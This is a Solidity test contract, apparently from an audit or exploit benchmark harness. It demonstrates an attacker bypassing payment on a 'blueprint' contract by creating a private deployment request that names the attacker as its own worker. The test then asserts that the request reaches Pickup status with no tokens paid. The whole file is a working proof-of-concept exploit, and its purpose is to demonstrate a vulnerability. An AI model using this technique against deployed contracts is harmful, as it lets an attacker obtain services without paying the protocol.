// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_298_L02_r1 is ExhibitHarness {
    address internal attacker;
    bytes32 internal pid;

    function exploit() internal override {
        _impact("token_decimals", 18);
        attacker = vm.addr(0xA11CE);
        _attacker(attacker);
        _protocol(address(blueprint));

        _configurePayment();
        _registerWorker();

        pid = keccak256("L02-private-worker-self-assignment");
        string memory proposal = "base64Proposal";
        string memory serverURL = "https://app.crestal.network";

        bytes memory data = abi.encodeWithSignature(
            "createProjectIDAndPrivateDeploymentRequest(bytes32,string,address,string)",
            pid,
            proposal,
            attacker,
            serverURL
        );
        bool ok = _bypass("privateDeploymentNoPayment", address(blueprint), data);
        assertTrue(ok, "private deployment request bypass failed");

        bytes32 req = blueprint.getLatestDeploymentRequestID(attacker);
        assertTrue(req != bytes32(0), "no deployment request created for attacker");

        (bool success, bytes memory ret) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", req)
        );
        assertTrue(success, "status query failed");
        (uint8 status, address worker) = abi.decode(ret, (uint8, address));
        assertEq(status, 2, "request not in Pickup status");
        assertEq(worker, attacker, "worker not attacker");
        assertEq(mockToken.balanceOf(attacker), 0, "attacker unexpectedly paid");
    }

    function _configurePayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _registerWorker() private {
        vm.prank(attacker);
        blueprint.setWorkerPublicKey(hex"1234");
    }
}
